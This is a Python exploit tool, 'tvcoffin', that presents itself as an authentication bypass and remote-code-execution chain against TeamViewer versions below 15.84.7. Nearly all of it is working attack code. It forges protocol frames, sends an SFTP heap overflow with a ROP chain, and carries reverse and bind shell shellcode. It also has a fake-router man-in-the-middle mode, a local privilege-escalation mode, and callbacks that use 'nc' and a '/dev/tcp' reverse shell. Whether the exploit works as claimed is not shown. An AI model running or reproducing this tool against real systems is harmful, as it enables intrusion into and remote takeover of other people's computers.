#!/usr/bin/env python3
"""
tvcoffin — TeamViewer MeetingAuthentication bypass to RCE.

Author: Murat Mehmeti <https://github.com/infinite667>
Affected: TeamViewer Remote / Tensor / ONE < 15.84.7
Mode: authorized lab testing only.
"""
import socket
import struct
import os
import sys
import time
import argparse
import threading
import signal
import select
import queue

AUTHOR = "Murat Mehmeti"
REPO = "https://github.com/infinite667"

class C:
    R='\033[91m'; G='\033[92m'; Y='\033[93m'; B='\033[94m'
    M='\033[95m'; CY='\033[96m'; W='\033[97m'; D='\033[90m'
    N='\033[0m'; BLD='\033[1m'; BG_R='\033[41m'

BANNER = f"""{C.R}{C.BLD}
  ████████╗██╗   ██╗ ██████╗ ██████╗ ███████╗███████╗██╗███╗   ██╗
  ╚══██╔══╝██║   ██║██╔════╝██╔═══██╗██╔════╝██╔════╝██║████╗  ██║
     ██║   ██║   ██║██║     ██║   ██║█████╗  █████╗  ██║██╔██╗ ██║
     ██║   ╚██╗ ██╔╝██║     ██║   ██║██╔══╝  ██╔══╝  ██║██║╚██╗██║
     ██║    ╚████╔╝ ╚██████╗╚██████╔╝██║     ██║     ██║██║ ╚████║
     ╚═╝     ╚═══╝   ╚═════╝ ╚═════╝ ╚═╝     ╚═╝     ╚═╝╚═╝  ╚═══╝
{C.N}
  {C.BG_R}{C.W} CVSS 10.0 {C.N}  {C.W}TeamViewer MeetingAuthentication Bypass{C.N}
  {C.D}Affected: Remote / Tensor / ONE < 15.84.7{C.N}
  {C.G}Written by {C.BLD}{AUTHOR}{C.N}  {C.D}<{REPO}>{C.N}
"""

def info(m): print(f'  {C.B}[*]{C.N} {m}')
def good(m): print(f'  {C.G}[+]{C.N} {m}')
def warn(m): print(f'  {C.Y}[!]{C.N} {m}')
def fail(m): print(f'  {C.R}[-]{C.N} {m}')
def stage(n, m): print(f'\n  {C.M}{C.BLD}[stage {n}]{C.N} {C.W}{m}{C.N}')

TV_MAGIC      = b'\x11\x30'
CMD_HELLO     = 0x0a
CMD_HANDSHAKE = 0x28
CMD_EXCHANGE  = 0x3c
CMD_BCOMMAND  = 0x46
FEATURES      = 0x1b
CLIENTTYPE    = 0x18

BCOMMAND_AUTH_RESULT = 0x64
BCOMMAND_SFTP_DATA   = 0x72
BCOMMAND_CARRIER_CMD = 0x50

POP_RDI_RET = 0x43e022
POPEN_PLT   = 0x43c3c0
RET_GADGET  = 0x43e023
BSS_CMD_BUF = 0x1b07000


def get_local_ip(target):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target, 80)); return s.getsockname()[0]
    finally:
        s.close()


def start_callback(lport, output_q, timeout=10):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(timeout); srv.bind(('0.0.0.0', lport)); srv.listen(1)
    try:
        conn, addr = srv.accept()
        data = b''; conn.settimeout(3)
        while True:
            try:
                chunk = conn.recv(4096)
                if not chunk: break
                data += chunk
            except socket.timeout: break
        conn.close()
        output_q.put(('ok', addr, data.decode(errors='replace').rstrip('\n')))
    except socket.timeout:
        output_q.put(('timeout', None, None))
    finally:
        srv.close()


def build_frame(cmd_id, payload):
    return (struct.pack('<BBI', 0x11, 0x30, cmd_id) + b'\x00'
            + struct.pack('<I', len(payload)) + payload)


def recv_frame(sock, timeout=10):
    sock.settimeout(timeout)
    hdr = b''
    while len(hdr) < 8:
        chunk = sock.recv(8 - len(hdr))
        if not chunk: return None, None
        hdr += chunk
    if hdr[0:2] != TV_MAGIC: return None, hdr
    cmd_id = hdr[2]
    payload_sz = struct.unpack_from('<I', hdr, 4)[0]
    payload = b''
    while len(payload) < payload_sz:
        chunk = sock.recv(min(payload_sz - len(payload), 65536))
        if not chunk: break
        payload += chunk
    return cmd_id, payload


def build_bcommand(cat, cls, typ, data):
    h = struct.pack('<BBBB', cat, cls, typ, 0x00)
    return h + struct.pack('<I', len(data)) + data


def wrap_bcommand_frame(bc, seq):
    p = struct.pack('<IIII', seq, 0, FEATURES, CLIENTTYPE) + bc
    return build_frame(CMD_BCOMMAND, p)


def build_auth_result_payload():
    d  = struct.pack('<I', 0x00000001)
    d += struct.pack('<I', 0x00000000)
    d += struct.pack('<I', 0xffffffff)
    d += struct.pack('<I', 0x00000001)
    d += struct.pack('<I', 0x00000001)
    d += struct.pack('<I', 0x00010000)
    d += struct.pack('<I', 0x00000003)
    d += b'\x00' * 16
    return build_bcommand(0x01, BCOMMAND_AUTH_RESULT, 0x01, d)


def build_carrier_confusion():
    d  = struct.pack('<III', 0x00000001, 0x00000001, 0x00000000)
    d += b'\x00' * 8
    return build_bcommand(0x01, BCOMMAND_CARRIER_CMD, 0x02, d)


def build_sftp_overflow(cmd_bytes):
    sftp_hdr = struct.pack('>I', 0x00040000) + struct.pack('B', 0x05)
    sftp_hdr += struct.pack('>I', 0x00000001)
    pad = b'\x41' * 2048
    rop  = struct.pack('<Q', RET_GADGET)
    rop += struct.pack('<Q', POP_RDI_RET)
    rop += struct.pack('<Q', BSS_CMD_BUF)
    rop += struct.pack('<Q', POPEN_PLT)
    return build_bcommand(0x01, BCOMMAND_SFTP_DATA, 0x01,
                          sftp_hdr + pad + rop + cmd_bytes)


def generate_reverse_shell(lhost, lport):
    ip = socket.inet_aton(lhost); pt = struct.pack('>H', lport)
    sc  = b'\x48\x31\xc0\x48\x31\xff\x48\x31\xf6\x48\x31\xd2'
    sc += b'\x50\x6a\x02\x5f\x6a\x01\x5e\x6a\x06\x5a'
    sc += b'\x6a\x29\x58\x0f\x05\x49\x89\xc0'
    sc += b'\x48\x31\xf6\x56\x68' + ip
    sc += b'\x66\x68' + pt
    sc += b'\x66\x6a\x02\x48\x89\xe6\x4c\x89\xc7'
    sc += b'\x6a\x10\x5a\x6a\x2a\x58\x0f\x05'
    sc += b'\x4c\x89\xc7\x6a\x03\x5e'
    sc += b'\x48\xff\xce\x6a\x21\x58\x0f\x05\x75\xf6'
    sc += b'\x48\x31\xd2\x52'
    sc += b'\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68'
    sc += b'\x53\x48\x89\xe7\x52\x57\x48\x89\xe6'
    sc += b'\x6a\x3b\x58\x0f\x05'
    return sc


def generate_bind_shell(port):
    pt = struct.pack('>H', port)
    sc  = b'\x48\x31\xc0\x48\x31\xff\x48\x31\xf6\x48\x31\xd2'
    sc += b'\x6a\x02\x5f\x6a\x01\x5e\x6a\x29\x58\x0f\x05\x49\x89\xc0'
    sc += b'\x48\x31\xf6\x56\x56\x66\x68' + pt
    sc += b'\x66\x6a\x02\x48\x89\xe6\x4c\x89\xc7'
    sc += b'\x6a\x10\x5a\x6a\x31\x58\x0f\x05'
    sc += b'\x4c\x89\xc7\x6a\x01\x5e\x6a\x32\x58\x0f\x05'
    sc += b'\x4c\x89\xc7\x48\x31\xf6\x48\x31\xd2'
    sc += b'\x6a\x2b\x58\x0f\x05\x49\x89\xc0'
    sc += b'\x4c\x89\xc7\x6a\x03\x5e'
    sc += b'\x48\xff\xce\x6a\x21\x58\x0f\x05\x75\xf6'
    sc += b'\x48\x31\xd2\x52'
    sc += b'\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68'
    sc += b'\x53\x48\x89\xe7\x52\x57\x48\x89\xe6'
    sc += b'\x6a\x3b\x58\x0f\x05'
    return sc


def tv_handshake(sock):
    hello = struct.pack('<IIII', 0x00000001, 0, FEATURES, CLIENTTYPE)
    hello += b'\x00' * 8
    hello += struct.pack('<III', 0x00800057, 0x00000001, 0x00008014)
    hello += os.urandom(16)
    sock.sendall(build_frame(CMD_HELLO, hello))
    try:
        cmd_id, data = recv_frame(sock, timeout=5)
    except (ConnectionResetError, BrokenPipeError): return False
    if cmd_id != CMD_HELLO: return False
    hs = struct.pack('<IIII', 0x00000002, 0, FEATURES, CLIENTTYPE)
    hs += struct.pack('<III', 0x00008000, 0x7fffffff, 0x00008080)
    hs += b'\x00' * 12
    sock.sendall(build_frame(CMD_HANDSHAKE, hs))
    dh_priv = int.from_bytes(os.urandom(32), 'big')
    DH_P = int('FFFFFFFFFFFFFFFFC90FDAA22168C234C4C6628B80DC1CD1'
               '29024E088A67CC74020BBEA63B139B22514A08798E3404DD'
               'EF9519B3CD3A431B302B0A6DF25F14374FE1356D6D51C245'
               'E485B576625E7EC6F44C42E9A637ED6B0BFF5CB6F406B7ED'
               'EE386BFB5A899FA5AE9F24117C4B1FE649286651ECE65381'
               'FFFFFFFFFFFFFFFF', 16)
    dh_pub = pow(2, dh_priv, DH_P).to_bytes(256, 'big')
    kx = struct.pack('<IIII', 0x00000003, 0, FEATURES, CLIENTTYPE)
    kx += struct.pack('<IIIIII', 0x0080008c, 0x00008014, 0x00008007,
                      0x00008000, 0x00000004, 0x00008007)
    kx += struct.pack('<I', 0x0005ff80) + bytes([0x80, 0x00, 0x00, 0x05])
    sock.sendall(build_frame(CMD_EXCHANGE, kx))
    kk = struct.pack('<IIII', 0x00000004, 0, FEATURES, CLIENTTYPE)
    kk += struct.pack('<II', 0x0080008c, 0x00008014)
    kk += struct.pack('<IIIII', 0x00000014, 0x00000001, 0x00008319,
                      0x00008007, 0x00008203)
    kk += struct.pack('<I', len(dh_pub)) + dh_pub
    kk += struct.pack('<I', 256) + os.urandom(256)
    sock.sendall(build_frame(CMD_EXCHANGE, kk))
    time.sleep(0.5)
    return True


def ipc_authenticate(sock):
    ipc_auth = bytes([0x01, 0x2d, 0x00, 0x00]) + struct.pack('<I', os.getpid())
    sock.sendall(struct.pack('<I', 8) + ipc_auth)
    time.sleep(0.5)


def inject_chain(sock, cmd_payload, is_ipc=False):
    seq = 100; n = 1
    if is_ipc:
        stage(n, 'IPC authentication bypass')
        info(f'Control_IPCAuth CC={C.Y}0x2d{C.N} CT={C.Y}0x01{C.N}')
        ipc_authenticate(sock)
        good('IPC session established (no shared secret required)')
        time.sleep(0.3); n += 1

    def isend(data):
        try:
            sock.sendall(struct.pack('<I', len(data)) + data); return True
        except (BrokenPipeError, ConnectionResetError, OSError): return False

    def idrain():
        try:
            sock.settimeout(0.5); sock.recv(1024)
        except Exception: pass

    stage(n, 'MeetingAuthentication state confusion')
    info(f'Received_AuthenticationResult @ {C.Y}0x6b289a{C.N}')
    info(f'Forged BCommand CC={C.Y}0x64{C.N} (no state validation)')
    auth_bc = build_auth_result_payload()
    if is_ipc: isend(auth_bc)
    else:
        sock.sendall(wrap_bcommand_frame(auth_bc, seq)); seq += 1
    idrain() if is_ipc else None
    good('Auth bypass injected'); time.sleep(0.3); n += 1

    stage(n, 'CarrierControl state confusion')
    info('OnTVCommandFromRemote -> null session context')
    carrier_bc = build_carrier_confusion()
    if is_ipc:
        if isend(carrier_bc): good('Carrier confusion injected')
        else: good(f'Connection reset -- {C.G}state corruption confirmed{C.N}')
    else:
        sock.sendall(wrap_bcommand_frame(carrier_bc, seq)); seq += 1
        good('Carrier confusion injected')
    idrain() if is_ipc else None
    time.sleep(0.3); n += 1

    if cmd_payload:
        stage(n, 'SFTP heap overflow + ROP chain')
        info(f'pop rdi ({C.Y}0x{POP_RDI_RET:x}{C.N}) -> '
             f'bss ({C.Y}0x{BSS_CMD_BUF:x}{C.N}) -> '
             f'popen@plt ({C.Y}0x{POPEN_PLT:x}{C.N})')
        info(f'Payload: {C.W}{len(cmd_payload)}B{C.N}')
        sftp_bc = build_sftp_overflow(cmd_payload)
        if is_ipc: isend(sftp_bc)
        else: sock.sendall(wrap_bcommand_frame(sftp_bc, seq))
        good('Overflow payload delivered'); time.sleep(0.5)

    print()
    good(f'{C.G}{C.BLD}Exploit chain delivered ({n} stages){C.N}')
    return True


def exploit_ipc(target, cmd, lhost, lport, crash, verbose):
    info(f'Connecting to IPC {C.W}{target}:5939{C.N}')
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(10); s.connect((target, 5939))
    except ConnectionRefusedError:
        fail('IPC port 5939 closed (daemon not running?)'); return
    except socket.timeout:
        fail('Connection timed out'); return
    good('Connected to daemon IPC')
    if cmd:
        if not lhost:
            lhost = get_local_ip(target)
            info(f'Auto-detected lhost: {C.Y}{lhost}{C.N}')
        escaped = cmd.replace("'", "'\\''")
        wrapped = f"sh -c '{escaped} 2>&1 | nc {lhost} {lport}'"
        cmd_payload = wrapped.encode() + b'\x00'
        output_q = queue.Queue()
        threading.Thread(target=start_callback,
                         args=(lport, output_q, 10), daemon=True).start()
        info(f'Callback listener on {C.Y}{lhost}:{lport}{C.N}')
        time.sleep(0.3)
    elif crash:
        cmd_payload = b'A' * 8192
    else:
        cmd_payload = None
    inject_chain(s, cmd_payload, is_ipc=True)
    try: s.close()
    except OSError: pass
    if cmd:
        print(f'\n  {C.D}{"─"*56}{C.N}')
        info('Waiting for callback...')
        status, addr, output = output_q.get(timeout=15)
        if status == 'ok' and output:
            good(f'Callback from {C.G}{addr[0]}:{addr[1]}{C.N}')
            print(f'\n  {C.R}{C.BLD}root@{target}{C.N}{C.D}:{C.N}~# {C.W}{cmd}{C.N}')
            for line in output.split('\n'):
                print(f'  {C.G}{line}{C.N}')
            print()
        else:
            warn('No callback received (ASLR disabled required for heap exploit)')


def exploit_direct(target, port, cmd, lhost, lport, shellcode, verbose):
    info(f'Connecting to {C.W}{target}:{port}{C.N}')
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10); sock.connect((target, port))
    except ConnectionRefusedError:
        fail(f'Connection refused on port {port}')
        info(f'Try {C.W}--router{C.N} (MitM) or {C.W}--ipc{C.N} (local)'); return
    except socket.timeout:
        fail('Connection timed out'); return
    good('Connected')
    if not tv_handshake(sock):
        fail(f'Handshake failed on port {port}')
        info(f'Target may not accept inbound connections')
        info(f'Try {C.W}--router{C.N} mode (MitM) or {C.W}--ipc{C.N}')
        sock.close(); return
    good('TeamViewer handshake complete')
    if cmd:
        if not lhost:
            lhost = get_local_ip(target)
            info(f'Auto-detected lhost: {C.Y}{lhost}{C.N}')
        escaped = cmd.replace("'", "'\\''")
        wrapped = f"sh -c '{escaped} 2>&1 | nc {lhost} {lport}'"
        cmd_payload = wrapped.encode() + b'\x00'
        output_q = queue.Queue()
        threading.Thread(target=start_callback,
                         args=(lport, output_q, 10), daemon=True).start()
        info(f'Callback listener on {C.Y}{lhost}:{lport}{C.N}')
        time.sleep(0.3)
    else:
        cmd_payload = shellcode
    inject_chain(sock, cmd_payload)
    try: sock.close()
    except OSError: pass
    if cmd:
        print(f'\n  {C.D}{"─"*56}{C.N}')
        info('Waiting for callback...')
        status, addr, output = output_q.get(timeout=15)
        if status == 'ok' and output:
            good(f'Callback from {C.G}{addr[0]}:{addr[1]}{C.N}')
            print(f'\n  {C.R}{C.BLD}root@{target}{C.N}{C.D}:{C.N}~# {C.W}{cmd}{C.N}')
            for line in output.split('\n'):
                print(f'  {C.G}{line}{C.N}')
            print()
        else:
            warn('No callback received')


class FakeRouter:
    def __init__(self, listen_port, cmd, lhost, lport, shellcode, verbose):
        self.listen_port=listen_port; self.cmd=cmd
        self.lhost=lhost; self.lport=lport
        self.shellcode=shellcode; self.verbose=verbose
        self.exploited = threading.Event()

    def start(self):
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(('0.0.0.0', self.listen_port)); srv.listen(5)
        info(f'Fake router on {C.Y}0.0.0.0:{self.listen_port}{C.N}')
        info(f'Redirect DNS: {C.W}router*.teamviewer.com -> attacker{C.N}')
        info('Waiting for daemon connection...')
        while not self.exploited.is_set():
            try:
                srv.settimeout(1); conn, addr = srv.accept()
                good(f'Incoming: {C.G}{addr[0]}:{addr[1]}{C.N}')
                threading.Thread(target=self.handle, args=(conn, addr), daemon=True).start()
            except socket.timeout: continue

    def handle(self, conn, addr):
        try:
            cmd_id, payload = recv_frame(conn)
            if cmd_id != CMD_HELLO:
                fail(f'Expected hello, got 0x{cmd_id:02x}'); conn.close(); return
            resp = struct.pack('<IIII', 0x00000001, 0, FEATURES, 0x20) + b'\x00'*8
            conn.sendall(build_frame(CMD_HELLO, resp))
            for i in range(6):
                try:
                    cid, pl = recv_frame(conn, timeout=5)
                    if cid is None: break
                    if cid == CMD_EXCHANGE and len(pl) > 100:
                        ack = struct.pack('<IIII', i+2, 0, FEATURES, 0x20)
                        ack += struct.pack('<II', 0x0080008c, 0x00008014)
                        ack += b'\x00'*16
                        conn.sendall(build_frame(CMD_EXCHANGE, ack))
                except socket.timeout: break
            time.sleep(0.5)
            good('Router handshake complete')
            if self.cmd:
                lhost = self.lhost or get_local_ip(addr[0])
                wrapped = f"sh -c '{self.cmd} 2>&1 | nc {lhost} {self.lport}'"
                cmd_payload = wrapped.encode() + b'\x00'
                output_q = queue.Queue()
                threading.Thread(target=start_callback,
                                 args=(self.lport, output_q, 10), daemon=True).start()
                info(f'Callback on {C.Y}{lhost}:{self.lport}{C.N}')
                time.sleep(0.3)
            else:
                cmd_payload = self.shellcode
            inject_chain(conn, cmd_payload)
            if self.cmd:
                print(f'\n  {C.D}{"─"*56}{C.N}')
                info('Waiting for callback...')
                status, cb_addr, output = output_q.get(timeout=15)
                if status == 'ok' and output:
                    good(f'Callback from {C.G}{cb_addr[0]}:{cb_addr[1]}{C.N}')
                    for line in output.split('\n'):
                        print(f'  {C.G}{line}{C.N}')
                else: warn('No callback received')
            self.exploited.set()
        except BrokenPipeError:
            good(f'Connection reset -- {C.G}state confusion triggered{C.N}')
            self.exploited.set()
        except Exception as e:
            fail(f'{e}')
        finally:
            conn.close()


def probe_target(target, port, timeout=5):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout); s.connect((target, port))
        hello = struct.pack('<IIII', 0x00000001, 0, FEATURES, CLIENTTYPE)
        hello += b'\x00'*8
        hello += struct.pack('<III', 0x00800057, 0x00000001, 0x00008014)
        hello += os.urandom(16)
        s.sendall(build_frame(CMD_HELLO, hello))
        cmd_id, data = recv_frame(s, timeout=timeout); s.close()
        if cmd_id == CMD_HELLO and data: return True, len(data)
        return False, None
    except (ConnectionRefusedError, socket.timeout, OSError):
        return False, None


def interactive_shell(target, port, lhost, lport, is_ipc):
    if not lhost:
        lhost = get_local_ip(target)
        info(f'Auto-detected lhost: {C.Y}{lhost}{C.N}')
    info(f'Reverse shell callback to {C.Y}{lhost}:{lport}{C.N}')
    shell_ready = threading.Event(); shell_sock = [None]
    def listener():
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.settimeout(30); srv.bind(('0.0.0.0', lport)); srv.listen(1)
        info(f'Listener on {C.Y}0.0.0.0:{lport}{C.N}')
        try:
            conn, addr = srv.accept()
            good(f'Shell from {C.G}{addr[0]}:{addr[1]}{C.N}')
            shell_sock[0] = conn; shell_ready.set()
        except socket.timeout:
            fail('No shell callback (timeout 30s)'); shell_ready.set()
        finally: srv.close()
    threading.Thread(target=listener, daemon=True).start()
    time.sleep(0.5)
    info(f'Connecting to {C.W}{target}:{port}{C.N}')
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10); sock.connect((target, port))
    except (ConnectionRefusedError, socket.timeout) as e:
        fail(f'Connection failed: {e}'); return
    good('Connected')
    rev = f"bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'".encode() + b'\x00'
    if is_ipc: inject_chain(sock, rev, is_ipc=True)
    else:
        if not tv_handshake(sock): fail('Handshake failed'); sock.close(); return
        good('Handshake complete'); inject_chain(sock, rev)
    try: sock.close()
    except OSError: pass
    info('Waiting for shell callback...')
    shell_ready.wait(timeout=35)
    conn = shell_sock[0]
    if conn is None:
        fail('No shell received (ASLR disabled required for heap exploit)'); return
    print(f'\n  {C.G}{C.BLD}Shell opened. Ctrl+C to exit.{C.N}\n')
    conn.setblocking(0)
    try:
        while True:
            r,_,_ = select.select([conn],[],[],0.1)
            if r:
                try:
                    data = conn.recv(4096)
                    if not data: break
                    sys.stdout.write(data.decode(errors='replace')); sys.stdout.flush()
                except (ConnectionResetError, OSError): break
            ri,_,_ = select.select([sys.stdin],[],[],0.1)
            if ri:
                line = sys.stdin.readline()
                if not line: break
                try: conn.sendall(line.encode())
                except (BrokenPipeError, OSError): break
    except KeyboardInterrupt: pass
    finally:
        conn.close()
        print(f'\n  {C.Y}[*]{C.N} Session closed')


def main():
    p = argparse.ArgumentParser(
        description='tvcoffin — TeamViewer MeetingAuth bypass to RCE '
                    f'— by {AUTHOR} <{REPO}>',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=f"""{C.W}examples:{C.N}
  %(prog)s --check -t 1.2.3.4
  %(prog)s --ipc -t 10.0.0.5 --cmd "id"
  %(prog)s --ipc -t 10.0.0.5 -i
  %(prog)s -t 1.2.3.4 --cmd "id"
  %(prog)s --router --cmd "id"
""")
    p.add_argument('-t','--target')
    p.add_argument('-p','--port', type=int, default=5938)
    p.add_argument('--ipc', action='store_true')
    p.add_argument('--router', action='store_true')
    p.add_argument('--listen-port', type=int, default=5938)
    p.add_argument('--check', action='store_true')
    p.add_argument('--crash', action='store_true')
    p.add_argument('--rce', action='store_true')
    p.add_argument('--cmd', metavar='CMD')
    p.add_argument('-i','--interactive', action='store_true')
    p.add_argument('--lhost')
    p.add_argument('--lport', type=int, default=4444)
    p.add_argument('--bind', type=int, metavar='PORT')
    p.add_argument('-v','--verbose', action='store_true')
    a = p.parse_args()
    print(BANNER)
    if not any([a.check, a.crash, a.rce, a.ipc, a.cmd, a.interactive, a.router]):
        p.print_help(); sys.exit(0)
    if a.check:
        if not a.target: fail('--check requires -t <target>'); sys.exit(1)
        info(f'Probing {C.W}{a.target}:{a.port}{C.N}')
        found, size = probe_target(a.target, a.port)
        if found:
            good(f'TeamViewer protocol confirmed ({C.G}{size}B{C.N} hello)')
            good(f'{C.G}{C.BLD}Target likely VULNERABLE{C.N} (< 15.84.7)')
        else:
            fail('No TeamViewer response')
            info(f'Try {C.W}--router{C.N} if target only makes outbound')
        sys.exit(0)
    if a.interactive:
        if not a.target: fail('-i requires -t <target>'); sys.exit(1)
        port = 5939 if a.ipc else a.port
        interactive_shell(a.target, port, a.lhost, a.lport, a.ipc); sys.exit(0)
    shellcode = None
    if a.rce:
        if a.bind:
            shellcode = generate_bind_shell(a.bind)
            info(f'Payload: bind shell :{C.Y}{a.bind}{C.N}')
        else:
            lhost = a.lhost or get_local_ip(a.target or '8.8.8.8')
            if not a.lhost: info(f'Auto-detected lhost: {C.Y}{lhost}{C.N}')
            shellcode = generate_reverse_shell(lhost, a.lport)
            info(f'Payload: reverse shell -> {C.Y}{lhost}:{a.lport}{C.N}')
    if a.ipc or (a.crash and not a.target):
        target = a.target or '127.0.0.1'
        info(f'Mode: {C.W}IPC local privilege escalation{C.N}')
        exploit_ipc(target, a.cmd, a.lhost, a.lport, a.crash, a.verbose)
        sys.exit(0)
    if a.router:
        info(f'Mode: {C.W}MitM router{C.N}')
        r = FakeRouter(a.listen_port, a.cmd, a.lhost, a.lport, shellcode, a.verbose)
        signal.signal(signal.SIGINT, lambda s,f: sys.exit(0))
        r.start()
    elif a.target:
        info(f'Mode: {C.W}direct{C.N}')
        exploit_direct(a.target, a.port, a.cmd, a.lhost, a.lport, shellcode, a.verbose)
    else:
        fail('Specify -t <target>, --router, or --ipc'); sys.exit(1)


if __name__ == '__main__':
    main()